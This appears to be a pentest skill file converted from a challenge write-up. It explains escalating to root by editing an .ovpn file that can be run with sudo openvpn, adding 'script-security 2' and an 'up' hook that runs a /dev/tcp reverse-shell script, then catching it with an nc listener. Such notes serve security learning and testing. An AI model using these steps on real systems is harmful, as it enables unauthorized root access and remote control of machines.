---
id: challenge-sudo-openvpn-privilege-escalation-92a71e
name: sudo openvpn privilege escalation
description: If we can execute openvpn command as root and we have a permission of editing the .ovpn file, we can escalate to privilege.
category: pwn
triggers: [sudo openvpn privilege escalation, general, unknown, sudo, openvpn, privilege, escalation]
tools: [netcat, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-33c2169fa68e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# sudo openvpn privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-33c2169fa68e.json` (`TECH-A8408EE163A917E1`)
**Source validation:** `imported`

## When to use

- sudo openvpn privilege escalation
- general
- Unknown

## Steps

### 1. Investigation

If we can execute openvpn command as root and we have a permission of editing the .ovpn file, we can escalate to privilege.

```bash
(root) /usr/sbin/openvpn /opt/example.ovpn
```

### 2. 1. Create a Payload

First create a shell script to reverse shell. For example, create /tmp/shell.sh. Replace with your local ip address. Then change the file permission so that root can execute this script.

```bash
#!/bin/bash

bash -i >& /dev/tcp//4444 0>&1
```

### 3. 1. Create a Payload (command 2)

First create a shell script to reverse shell. For example, create /tmp/shell.sh. Replace with your local ip address. Then change the file permission so that root can execute this script.

```bash
chmod +x /tmp/shell.sh
```

### 4. 2. Edit .ovpn File

Next edit the .ovpn file. We need to add "script-security 2" and "up /tmp/shell.sh" into the header.

```bash
# /opt/example.ovpn
...
script-security 2
up /tmp/shell.sh

-----BEGIN CERTIFICATE-----
...
```

### 5. 3. Reverse Shell

In local machine, start a listener. Now execute openvpn command as root. This command executes our shell.sh, so we should get a root shell.

```bash
nc -lvnp 4444
```

### 6. 3. Reverse Shell (command 2)

In local machine, start a listener. Now execute openvpn command as root. This command executes our shell.sh, so we should get a root shell.

```bash
sudo /usr/sbin/openvpn /opt/example.ovpn
```

## Placeholders to review

`BEGIN`, `CERTIFICATE`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
